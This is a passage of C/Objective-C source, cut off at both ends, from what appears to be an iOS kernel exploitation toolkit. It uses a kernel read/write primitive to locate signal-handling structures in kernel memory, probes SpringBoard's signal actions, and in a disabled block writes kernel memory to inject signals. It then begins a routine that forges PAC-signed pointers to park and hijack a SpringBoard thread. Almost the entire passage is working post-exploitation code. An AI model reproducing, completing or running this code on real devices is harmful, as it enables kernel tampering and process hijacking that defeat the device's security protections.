        hasSlide ? @"" : @"unresolved/", (uint64_t)slide);
}

static _Atomic unsigned gRCDuoSignalProbeCount;
static _Atomic unsigned gRCDuoSignalInjectionCount;

typedef struct {
    _Atomic int phase;
    _Atomic mach_port_t threadPort;
    BOOL blockSignal;
} RCDuoSignalInjectionContext;

static void RCDuoSignalProbeHandler(int signalNumber) {
    (void)signalNumber;
    atomic_fetch_add_explicit(&gRCDuoSignalProbeCount, 1,
                              memory_order_relaxed);
}

static void RCDuoSignalInjectionHandler(int signalNumber) {
    (void)signalNumber;
    atomic_fetch_add_explicit(&gRCDuoSignalInjectionCount, 1,
                              memory_order_relaxed);
}

static void *RCDuoSignalInjectionThread(void *rawContext) {
    RCDuoSignalInjectionContext *context = rawContext;
    sigset_t set;
    sigemptyset(&set);
    sigaddset(&set, SIGUSR1);
    (void)pthread_sigmask(context->blockSignal ? SIG_BLOCK : SIG_UNBLOCK,
                          &set, NULL);
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_release);
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    while (atomic_load_explicit(&context->phase,
                                memory_order_acquire) == 1) {
        usleep(500);
    }
    return NULL;
}

static BOOL RCWaitSignalInjectionThread(RCDuoSignalInjectionContext *context,
                                        NSError **error,
                                        NSString *label) {
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&context->phase,
                                 memory_order_acquire) == 1 &&
            MACH_PORT_VALID(atomic_load_explicit(&context->threadPort,
                                                  memory_order_acquire))) {
            return YES;
        }
        usleep(10000);
    }
    if (error) *error = RCError(128, [NSString stringWithFormat:
        @"%@ did not publish its thread port", label]);
    return NO;
}

static BOOL RCReadSignalProbeSnapshot(uint64_t proc, void *snapshot,
                                      size_t size, NSError **error,
                                      NSString *label) {
    uint8_t *bytes = snapshot;
    for (size_t offset = 0; offset < size; offset += 16) {
        size_t chunk = MIN((size_t)16, size - offset);
        if (!RCRead(proc + offset, bytes + offset, chunk, error,
                    [NSString stringWithFormat:@"%@ +0x%zx", label,
                                               offset])) return NO;
    }
    return YES;
}

BOOL krw_duo_signal_layout_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(122,
            @"signal layout probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalProbeDumpSize = 0x600,
        RCSignalProbeFirstOffset = 0x80,
        RCSignalProbeLastOffset = 0x300,
    };
    const int firstSignal = SIGUSR1;
    const int secondSignal = SIGUSR2;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    uint8_t before[RCSignalProbeDumpSize] = {0};
    uint8_t installed[RCSignalProbeDumpSize] = {0};
    uint8_t restored[RCSignalProbeDumpSize] = {0};
    uint8_t target[RCSignalProbeDumpSize] = {0};
    uint64_t selfProc = 0, targetProc = 0;
    uint32_t sigactsOffset = UINT32_MAX;
    struct sigaction oldFirst = {0}, oldSecond = {0};
    BOOL firstInstalled = NO, secondInstalled = NO;
    BOOL sessionOpen = NO, passed = NO;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal layout bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError) ||
        !RCReadSignalProbeSnapshot(selfProc, before, sizeof(before),
                                   &operationError,
                                   @"signal layout self snapshot")) {
        goto cleanup;
    }
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal layout target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"signal layout target was not SpringBoard");
        goto cleanup;
    }

    struct sigaction action = {0};
    action.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&action.sa_mask);
    if (sigaction(firstSignal, &action, &oldFirst) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"temporary SIGUSR1 action failed: %s", strerror(errno)]);
        goto cleanup;
    }
    firstInstalled = YES;
    if (sigaction(secondSignal, &action, &oldSecond) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"temporary SIGUSR2 action failed: %s", strerror(errno)]);
        goto cleanup;
    }
    secondInstalled = YES;
    if (!RCReadSignalProbeSnapshot(selfProc, installed, sizeof(installed),
                                   &operationError,
                                   @"signal layout installed snapshot")) {
        goto cleanup;
    }

    if (sigaction(secondSignal, &oldSecond, NULL) != 0 ||
        sigaction(firstSignal, &oldFirst, NULL) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"temporary signal-action restore failed: %s", strerror(errno)]);
        goto cleanup;
    }
    secondInstalled = NO;
    firstInstalled = NO;
    if (!RCReadSignalProbeSnapshot(selfProc, restored, sizeof(restored),
                                   &operationError,
                                   @"signal layout restored snapshot") ||
        !RCReadSignalProbeSnapshot(targetProc, target, sizeof(target),
                                   &operationError,
                                   @"signal layout target snapshot")) {
        goto cleanup;
    }

    for (uint32_t offset = RCSignalProbeFirstOffset;
         offset <= RCSignalProbeLastOffset; offset += 8) {
        uint32_t firstAction = offset + firstSignal * sizeof(uint64_t);
        uint32_t secondAction = offset + secondSignal * sizeof(uint64_t);
        uint32_t firstTramp = firstAction + 32 * sizeof(uint64_t);
        uint32_t secondTramp = secondAction + 32 * sizeof(uint64_t);
        if (secondTramp + sizeof(uint64_t) > sizeof(installed)) break;
        uint64_t beforeFirst = 0, beforeSecond = 0;
        uint64_t beforeFirstTramp = 0, beforeSecondTramp = 0;
        uint64_t afterFirst = 0, afterSecond = 0;
        uint64_t afterFirstTramp = 0, afterSecondTramp = 0;
        uint64_t restoredFirst = 0, restoredSecond = 0;
        uint64_t restoredFirstTramp = 0, restoredSecondTramp = 0;
        memcpy(&beforeFirst, before + firstAction, sizeof(beforeFirst));
        memcpy(&beforeSecond, before + secondAction, sizeof(beforeSecond));
        memcpy(&afterFirst, installed + firstAction, sizeof(afterFirst));
        memcpy(&afterSecond, installed + secondAction, sizeof(afterSecond));
        memcpy(&afterFirstTramp, installed + firstTramp,
               sizeof(afterFirstTramp));
        memcpy(&afterSecondTramp, installed + secondTramp,
               sizeof(afterSecondTramp));
        memcpy(&beforeFirstTramp, before + firstTramp,
               sizeof(beforeFirstTramp));
        memcpy(&beforeSecondTramp, before + secondTramp,
               sizeof(beforeSecondTramp));
        memcpy(&restoredFirst, restored + firstAction,
               sizeof(restoredFirst));
        memcpy(&restoredSecond, restored + secondAction,
               sizeof(restoredSecond));
        memcpy(&restoredFirstTramp, restored + firstTramp,
               sizeof(restoredFirstTramp));
        memcpy(&restoredSecondTramp, restored + secondTramp,
               sizeof(restoredSecondTramp));
        if (afterFirst == 0 || afterFirstTramp == 0 ||
            afterFirst != afterSecond ||
            afterFirstTramp != afterSecondTramp ||
            afterFirst == beforeFirst || afterSecond == beforeSecond ||
            restoredFirst != beforeFirst || restoredSecond != beforeSecond) {
            continue;
        }
        RCLog(logger,
            @"RC DUO SIGNAL_LAYOUT candidate=0x%x handler=0x%016llx trampoline=0x%016llx restored_trampoline=0x%016llx/0x%016llx previous_trampoline=0x%016llx/0x%016llx",
            offset, afterFirst, afterFirstTramp, restoredFirstTramp,
            restoredSecondTramp, beforeFirstTramp, beforeSecondTramp);
        if (sigactsOffset != UINT32_MAX) {
            operationError = RCError(123,
                @"signal layout discovery was ambiguous");
            goto cleanup;
        }
        sigactsOffset = offset;
    }
    if (sigactsOffset == UINT32_MAX) {
        unsigned changes = 0;
        for (uint32_t offset = 0; offset + 8 <= sizeof(installed) &&
             changes < 24; offset += 8) {
            uint64_t beforeValue = 0, installedValue = 0, restoredValue = 0;
            memcpy(&beforeValue, before + offset, sizeof(beforeValue));
            memcpy(&installedValue, installed + offset,
                   sizeof(installedValue));
            memcpy(&restoredValue, restored + offset,
                   sizeof(restoredValue));
            if (beforeValue == installedValue) continue;
            RCLog(logger,
                @"RC DUO SIGNAL_LAYOUT diff=0x%x before=0x%016llx installed=0x%016llx restored=0x%016llx",
                offset, beforeValue, installedValue, restoredValue);
            ++changes;
        }
        operationError = RCError(124,
            @"signal layout discovery found no exact restored action pair");
        goto cleanup;
    }

    uint32_t firstActionOffset = sigactsOffset +
        firstSignal * sizeof(uint64_t);
    uint32_t firstTrampOffset = firstActionOffset +
        32 * sizeof(uint64_t);
    uint64_t storedHandler = 0, storedTrampoline = 0;
    memcpy(&storedHandler, installed + firstActionOffset,
           sizeof(storedHandler));
    memcpy(&storedTrampoline, installed + firstTrampOffset,
           sizeof(storedTrampoline));
    uint64_t canonicalHandler =
        (uint64_t)(uintptr_t)RCDuoSignalProbeHandler & kDuoUserVAMask;
    uint64_t locallySignedHandler = RCLocalPACIA(canonicalHandler, 0);
    BOOL handlerCanonical = storedHandler == canonicalHandler;
    BOOL handlerPAC = storedHandler == locallySignedHandler;
    if (!handlerCanonical && !handlerPAC) {
        operationError = RCError(125, [NSString stringWithFormat:
            @"signal handler storage signature mismatch stored=0x%016llx canonical=0x%016llx pacia0=0x%016llx",
            storedHandler, canonicalHandler, locallySignedHandler]);
        goto cleanup;
    }
    uint64_t canonicalTrampoline = storedTrampoline & kDuoUserVAMask;
    if (canonicalTrampoline == 0 || canonicalTrampoline >= kDuoUserVAMask) {
        operationError = RCError(126,
            @"signal trampoline was not a canonical user address");
        goto cleanup;
    }

    uint32_t targetIgnore = 0, targetCatch = 0;
    memcpy(&targetIgnore, target + 0x54c, sizeof(targetIgnore));
    memcpy(&targetCatch, target + 0x550, sizeof(targetCatch));
    uint64_t targetFirstAction = 0, targetSecondAction = 0;
    uint64_t targetFirstTramp = 0, targetSecondTramp = 0;
    memcpy(&targetFirstAction, target + firstActionOffset,
           sizeof(targetFirstAction));
    memcpy(&targetSecondAction,
           target + sigactsOffset + secondSignal * sizeof(uint64_t),
           sizeof(targetSecondAction));
    memcpy(&targetFirstTramp, target + firstTrampOffset,
           sizeof(targetFirstTramp));
    memcpy(&targetSecondTramp,
           target + sigactsOffset + 32 * sizeof(uint64_t) +
               secondSignal * sizeof(uint64_t),
           sizeof(targetSecondTramp));

    errno = 0;
    int killResult = kill(targetPID, 0);
    int killError = errno;
    RCLog(logger,
        @"RC DUO SIGNAL_LAYOUT pass=1 pid=%d self_proc=0x%016llx target_proc=0x%016llx sigacts=0x%x handler_mode=%@ handler=0x%016llx trampoline=0x%016llx kill0=%d errno=%d",
        targetPID, selfProc, targetProc, sigactsOffset,
        handlerPAC ? @"pacia0" : @"canonical", storedHandler,
        canonicalTrampoline, killResult, killError);
    RCLog(logger,
        @"RC DUO SIGNAL_LAYOUT target_ignore=0x%08x target_catch=0x%08x usr1_action=0x%016llx usr1_tramp=0x%016llx usr2_action=0x%016llx usr2_tramp=0x%016llx",
        targetIgnore, targetCatch, targetFirstAction, targetFirstTramp,
        targetSecondAction, targetSecondTramp);
    passed = killResult == 0;
    if (!passed) operationError = RCError(killError,
        [NSString stringWithFormat:
            @"SpringBoard signal permission check failed: %s",
            strerror(killError)]);

cleanup:
    if (secondInstalled) (void)sigaction(secondSignal, &oldSecond, NULL);
    if (firstInstalled) (void)sigaction(firstSignal, &oldFirst, NULL);
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                [NSString stringWithFormat:
                    @"signal layout bulk cleanup failed: %@",
                    krw_last_error().length ? krw_last_error() : @"unknown"]);
        }
    }
    if (!passed && error) *error = operationError ?: RCError(127,
        @"signal layout probe failed");
    return passed;
}

#if 0
/* Retained only as a record of the rejected broad-scan experiment.  Reading
 * thread+0x500 through a fixed 0x800 range crosses the per-allocation kernel
 * pointer-tag boundary on 24A94425 and must never be executed. */
BOOL RCRejectedBroadSignalInjectionProbe(krw_log_block_t logger,
                                         NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(129,
            @"signal injection probe requires exact Duo KRW");
        return NO;
    }
    enum {
        RCSignalScanStart = 0x500,
        RCSignalScanSize = 0x800,
        RCASTBSD = 0x80,
    };
    const uint32_t signalBit = UINT32_C(1) << (SIGUSR1 - 1);
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    struct sigaction oldAction = {0};
    BOOL actionInstalled = NO, sessionOpen = NO, passed = NO;
    pthread_t discoveryPthread = NULL, deliveryPthread = NULL;
    RCDuoSignalInjectionContext discovery = {0}, delivery = {0};
    mach_port_t discoveryMach = MACH_PORT_NULL;
    mach_port_t deliveryMach = MACH_PORT_NULL;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t discoveryThread = 0, deliveryThread = 0;
    uint8_t before[RCSignalScanSize] = {0};
    uint8_t pending[RCSignalScanSize] = {0};
    uint32_t siglistCombinedOffset = UINT32_MAX;
    BOOL discoveryCreated = NO, deliveryCreated = NO;

    struct sigaction action = {0};
    action.sa_handler = RCDuoSignalInjectionHandler;
    sigemptyset(&action.sa_mask);
    if (sigaction(SIGUSR1, &action, &oldAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"signal injection sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    actionInstalled = YES;
    atomic_store_explicit(&gRCDuoSignalInjectionCount, 0,
                          memory_order_relaxed);

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal injection bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;

    discovery.blockSignal = YES;
    int createResult = pthread_create(&discoveryPthread, NULL,
        RCDuoSignalInjectionThread, &discovery);
    if (createResult != 0 || !discoveryPthread) {
        operationError = RCError(createResult,
            @"signal-offset discovery pthread_create failed");
        goto cleanup;
    }
    discoveryCreated = YES;
    if (!RCWaitSignalInjectionThread(&discovery, &operationError,
                                     @"signal-offset discovery thread")) {
        goto cleanup;
    }
    discoveryMach = atomic_load_explicit(&discovery.threadPort,
                                         memory_order_acquire);
    if (!RCResolvePortKobject(selfTask, discoveryMach, &discoveryThread,
                              &operationError) ||
        !RCReadSignalProbeSnapshot(discoveryThread + RCSignalScanStart,
                                   before, sizeof(before), &operationError,
                                   @"signal-offset before")) {
        goto cleanup;
    }
    int killResult = pthread_kill(discoveryPthread, SIGUSR1);
    if (killResult != 0) {
        operationError = RCError(killResult,
            @"blocked pthread_kill discovery failed");
        goto cleanup;
    }
    usleep(50000);
    if (!RCReadSignalProbeSnapshot(discoveryThread + RCSignalScanStart,
                                   pending, sizeof(pending), &operationError,
                                   @"signal-offset pending")) {
        goto cleanup;
    }
    unsigned candidates = 0;
    for (uint32_t offset = 0; offset + sizeof(uint32_t) <= sizeof(before);
         offset += sizeof(uint32_t)) {
        uint32_t oldValue = 0, newValue = 0;
        memcpy(&oldValue, before + offset, sizeof(oldValue));
        memcpy(&newValue, pending + offset, sizeof(newValue));
        if ((oldValue & signalBit) == 0 &&
            newValue == (oldValue | signalBit)) {
            siglistCombinedOffset = RCSignalScanStart + offset;
            ++candidates;
            RCLog(logger,
                @"RC DUO SIGNAL_INJECT siglist_candidate=0x%x before=0x%08x pending=0x%08x",
                siglistCombinedOffset, oldValue, newValue);
        }
    }
    if (candidates != 1) {
        operationError = RCError(130, [NSString stringWithFormat:
            @"signal-offset discovery found %u exact candidates", candidates]);
        goto cleanup;
    }

    atomic_store_explicit(&discovery.phase, 2, memory_order_release);
    pthread_join(discoveryPthread, NULL);
    discoveryCreated = NO;
    discoveryPthread = NULL;
    if (MACH_PORT_VALID(discoveryMach)) {
        mach_port_deallocate(mach_task_self(), discoveryMach);
        discoveryMach = MACH_PORT_NULL;
    }

    delivery.blockSignal = NO;
    createResult = pthread_create(&deliveryPthread, NULL,
        RCDuoSignalInjectionThread, &delivery);
    if (createResult != 0 || !deliveryPthread) {
        operationError = RCError(createResult,
            @"signal-delivery pthread_create failed");
        goto cleanup;
    }
    deliveryCreated = YES;
    if (!RCWaitSignalInjectionThread(&delivery, &operationError,
                                     @"signal-delivery thread")) {
        goto cleanup;
    }
    deliveryMach = atomic_load_explicit(&delivery.threadPort,
                                        memory_order_acquire);
    if (!RCResolvePortKobject(selfTask, deliveryMach, &deliveryThread,
                              &operationError)) goto cleanup;

    uint64_t siglistAddress = deliveryThread + siglistCombinedOffset;
    uint64_t siglistWordAddress = siglistAddress & ~UINT64_C(7);
    uint64_t astWordAddress = deliveryThread + (o->thread_ast & ~7U);
    uint64_t originalSiglistWord = 0, originalASTWord = 0;
    if (!RCRead64(siglistWordAddress, &originalSiglistWord,
                  &operationError, @"delivery uu_siglist qword") ||
        !RCRead64(astWordAddress, &originalASTWord,
                  &operationError, @"delivery AST qword")) goto cleanup;
    unsigned sigShift = (siglistAddress & 7U) * 8U;
    uint64_t pendingBit = (uint64_t)signalBit << sigShift;
    unsigned astShift = (o->thread_ast & 7U) * 8U;
    uint64_t astBit = (uint64_t)RCASTBSD << astShift;
    if ((originalSiglistWord & pendingBit) != 0 ||
        (originalASTWord & astBit) != 0) {
        operationError = RCError(131,
            @"delivery helper already carried SIGUSR1 or AST_BSD");
        goto cleanup;
    }
    uint64_t injectedSiglistWord = originalSiglistWord | pendingBit;
    uint64_t injectedASTWord = originalASTWord | astBit;
    if (!RCWrite64(siglistWordAddress, injectedSiglistWord,
                   &operationError, @"delivery pending SIGUSR1") ||
        !RCRead64(astWordAddress, &originalASTWord,
                  &operationError, @"delivery AST retarget")) goto cleanup;
    injectedASTWord = originalASTWord | astBit;
    if (!RCWrite64(astWordAddress, injectedASTWord,
                   &operationError, @"delivery AST_BSD")) goto cleanup;

    kern_return_t kr = thread_suspend(deliveryMach);
    if (kr == KERN_SUCCESS) kr = thread_resume(deliveryMach);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(kr,
            @"delivery helper context-switch nudge failed");
        goto cleanup;
    }
    for (unsigned tick = 0; tick < 300; ++tick) {
        if (atomic_load_explicit(&gRCDuoSignalInjectionCount,
                                 memory_order_acquire) != 0) break;
        usleep(10000);
    }
    unsigned delivered = atomic_load_explicit(
        &gRCDuoSignalInjectionCount, memory_order_acquire);
    uint64_t finalSiglistWord = 0, finalASTWord = 0;
    BOOL finalRead = RCRead64(siglistWordAddress, &finalSiglistWord,
                              &operationError,
                              @"delivery final uu_siglist") &&
        RCRead64(astWordAddress, &finalASTWord, &operationError,
                 @"delivery final AST");
    if (!finalRead || delivered != 1 ||
        (finalSiglistWord & pendingBit) != 0) {
        if (!operationError) operationError = RCError(132,
            [NSString stringWithFormat:
                @"direct signal delivery failed count=%u pending=0x%016llx ast=0x%016llx",
                delivered, finalSiglistWord, finalASTWord]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_INJECT pass=1 thread_to_siglist=0x%x thread=0x%016llx delivered=%u pending_final=0x%016llx ast_final=0x%016llx",
        siglistCombinedOffset, deliveryThread, delivered,
        finalSiglistWord, finalASTWord);
    passed = YES;

cleanup:
    if (deliveryCreated) {
        atomic_store_explicit(&delivery.phase, 2, memory_order_release);
        if (deliveryPthread) pthread_join(deliveryPthread, NULL);
    }
    if (MACH_PORT_VALID(deliveryMach))
        mach_port_deallocate(mach_task_self(), deliveryMach);
    if (discoveryCreated) {
        atomic_store_explicit(&discovery.phase, 2, memory_order_release);
        if (discoveryPthread) pthread_join(discoveryPthread, NULL);
    }
    if (MACH_PORT_VALID(discoveryMach))
        mach_port_deallocate(mach_task_self(), discoveryMach);
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                [NSString stringWithFormat:
                    @"signal injection bulk cleanup failed: %@",
                    krw_last_error().length ? krw_last_error() : @"unknown"]);
        }
    }
    if (actionInstalled) (void)sigaction(SIGUSR1, &oldAction, NULL);
    if (!passed && error) *error = operationError ?: RCError(133,
        @"signal injection probe failed");
    return passed;
}
#endif

BOOL krw_duo_signal_injection_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(129,
            @"signal offset probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCProcUthreadList = 0x90,
        RCThreadZoneElementSize = 0x7e8,
        RCUthreadSnapshotMaximum = 0x300,
    };
    const uint32_t signalBit = UINT32_C(1) << (SIGUSR1 - 1);
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    struct sigaction oldAction = {0};
    BOOL actionInstalled = NO, sessionOpen = NO, helperCreated = NO;
    BOOL passed = NO;
    pthread_t helperPthread = NULL;
    RCDuoSignalInjectionContext helper = {0};
    mach_port_t helperMach = MACH_PORT_NULL;
    uint64_t selfProc = 0, selfTask = 0, helperThread = 0;
    uint64_t firstThread = 0, firstUthread = 0, helperUthread = 0;
    uint8_t firstSnapshot[RCUthreadSnapshotMaximum] = {0};
    uint8_t before[RCUthreadSnapshotMaximum] = {0};
    uint8_t pending[RCUthreadSnapshotMaximum] = {0};

    struct sigaction action = {0};
    action.sa_handler = RCDuoSignalInjectionHandler;
    sigemptyset(&action.sa_mask);
    if (sigaction(SIGUSR1, &action, &oldAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"signal offset sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    actionInstalled = YES;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal offset bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;

    helper.blockSignal = YES;
    int createResult = pthread_create(&helperPthread, NULL,
        RCDuoSignalInjectionThread, &helper);
    if (createResult != 0 || !helperPthread) {
        operationError = RCError(createResult,
            @"signal offset helper pthread_create failed");
        goto cleanup;
    }
    helperCreated = YES;
    if (!RCWaitSignalInjectionThread(&helper, &operationError,
                                     @"signal offset helper")) goto cleanup;
    helperMach = atomic_load_explicit(&helper.threadPort,
                                      memory_order_acquire);
    if (!RCResolvePortKobject(selfTask, helperMach, &helperThread,
                              &operationError) ||
        !RCReadPointer(selfTask + o->task_threads, &firstThread,
                       &operationError, @"self first thread") ||
        !RCReadPointer(selfProc + RCProcUthreadList, &firstUthread,
                       &operationError, @"self first uthread")) goto cleanup;

    uint64_t firstThreadVA = firstThread & RCVAMask();
    uint64_t firstUthreadVA = firstUthread & RCVAMask();
    if (firstUthreadVA <= firstThreadVA) {
        operationError = RCError(134,
            @"uthread list did not follow the task's first thread");
        goto cleanup;
    }
    uint64_t threadSize64 = firstUthreadVA - firstThreadVA;
    if ((threadSize64 & 7) != 0 || threadSize64 < 0x508 ||
        threadSize64 > 0x600 ||
        threadSize64 >= RCThreadZoneElementSize) {
        operationError = RCError(135, [NSString stringWithFormat:
            @"implausible exact thread size 0x%llx", threadSize64]);
        goto cleanup;
    }
    uint32_t threadSize = (uint32_t)threadSize64;
    uint32_t uthreadSize = RCThreadZoneElementSize - threadSize;
    if (uthreadSize < 0x180 ||
        uthreadSize > sizeof(firstSnapshot)) {
        operationError = RCError(136, [NSString stringWithFormat:
            @"implausible exact uthread size 0x%x", uthreadSize]);
        goto cleanup;
    }
    if (!RCReadSignalProbeSnapshot(firstUthread, firstSnapshot, uthreadSize,
                                   &operationError,
                                   @"first tagged uthread")) goto cleanup;

    uint64_t listHeadVA = (selfProc + RCProcUthreadList) & RCVAMask();
    uint32_t listOffset = UINT32_MAX;
    unsigned listCandidates = 0;
    for (uint32_t offset = 8; offset + 8 <= uthreadSize; offset += 8) {
        uint64_t raw = 0;
        memcpy(&raw, firstSnapshot + offset, sizeof(raw));
        if ((raw & RCVAMask()) == listHeadVA) {
            listOffset = offset - 8;
            ++listCandidates;
        }
    }
    if (listCandidates != 1) {
        operationError = RCError(137, [NSString stringWithFormat:
            @"uthread list linkage found %u exact candidates",
            listCandidates]);
        goto cleanup;
    }

    uint64_t helperThreadVA = helperThread & RCVAMask();
    uint64_t currentUthread = firstUthread;
    unsigned traversed = 0;
    for (; traversed < 128 && currentUthread; ++traversed) {
        uint64_t currentVA = currentUthread & RCVAMask();
        if (currentVA == helperThreadVA + threadSize) {
            helperUthread = currentUthread;
            break;
        }
        uint64_t rawNext = 0;
        if (!RCRead64(currentUthread + listOffset, &rawNext,
                      &operationError, @"uthread list next")) goto cleanup;
        if (!rawNext) break;
        currentUthread = RCPointerForAccess(rawNext);
        if (!RCIsKernelPointer(currentUthread)) {
            operationError = RCError(138,
                @"uthread list contained an invalid tagged pointer");
            goto cleanup;
        }
    }
    if (!helperUthread) {
        operationError = RCError(139,
            @"signal helper was absent from the proc uthread list");
        goto cleanup;
    }

    if (!RCReadSignalProbeSnapshot(helperUthread, before, uthreadSize,
                                   &operationError,
                                   @"helper tagged uthread before")) {
        goto cleanup;
    }
    int killResult = pthread_kill(helperPthread, SIGUSR1);
    if (killResult != 0) {
        operationError = RCError(killResult,
            @"blocked pthread_kill offset discovery failed");
        goto cleanup;
    }
    usleep(50000);
    if (!RCReadSignalProbeSnapshot(helperUthread, pending, uthreadSize,
                                   &operationError,
                                   @"helper tagged uthread pending")) {
        goto cleanup;
    }
    uint32_t siglistOffset = UINT32_MAX;
    unsigned siglistCandidates = 0;
    for (uint32_t offset = 0; offset + 4 <= uthreadSize; offset += 4) {
        uint32_t oldValue = 0, newValue = 0;
        memcpy(&oldValue, before + offset, sizeof(oldValue));
        memcpy(&newValue, pending + offset, sizeof(newValue));
        if ((oldValue & signalBit) == 0 &&
            newValue == (oldValue | signalBit)) {
            siglistOffset = offset;
            ++siglistCandidates;
        }
    }
    if (siglistCandidates != 1) {
        operationError = RCError(140, [NSString stringWithFormat:
            @"uu_siglist discovery found %u exact candidates",
            siglistCandidates]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_OFFSETS pass=1 zone=0x%x thread=0x%x uthread=0x%x list=0x%x siglist=0x%x combined=0x%x traversed=%u",
        RCThreadZoneElementSize, threadSize, uthreadSize, listOffset,
        siglistOffset, threadSize + siglistOffset, traversed + 1);
    passed = YES;

cleanup:
    if (helperCreated) {
        atomic_store_explicit(&helper.phase, 2, memory_order_release);
        if (helperPthread) pthread_join(helperPthread, NULL);
    }
    if (MACH_PORT_VALID(helperMach))
        mach_port_deallocate(mach_task_self(), helperMach);
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                [NSString stringWithFormat:
                    @"signal offset bulk cleanup failed: %@",
                    krw_last_error().length ? krw_last_error() : @"unknown"]);
        }
    }
    if (actionInstalled) (void)sigaction(SIGUSR1, &oldAction, NULL);
    if (!passed && error) *error = operationError ?: RCError(141,
        @"signal offset discovery failed");
    return passed;
}

BOOL krw_duo_signal_park_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(142,
            @"signal park probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalActionCount = 32,
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 7,
    };
    const int kickSignal = SIGUSR1;
    const int parkSignal = SIGUSR2;
    const uint32_t kickBit = UINT32_C(1) << (kickSignal - 1);
    const uint32_t parkBit = UINT32_C(1) << (parkSignal - 1);
    const uint32_t signalBits = kickBit | parkBit;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, localActionInstalled = NO;
    BOOL armed = NO, parked = NO, released = NO, passed = NO;
    struct sigaction oldLocalAction = {0};
    RCDuoPACSigner signer;
    RCInitializePACSigner(&signer);
    BOOL signerPrepared = NO;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t pausePC = 0, getpidPC = 0, trampoline = 0;
    uint64_t signedPause = 0, signedGetpid = 0;
    uint64_t baselineState = 0, parkedState = 0;
    RCDuoSavedStateHead baselineHead = {0}, liveHead = {0};
    RCDuoSavedStateTail baselineTail = {0}, liveTail = {0};
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    unsigned writtenFields = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal park bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
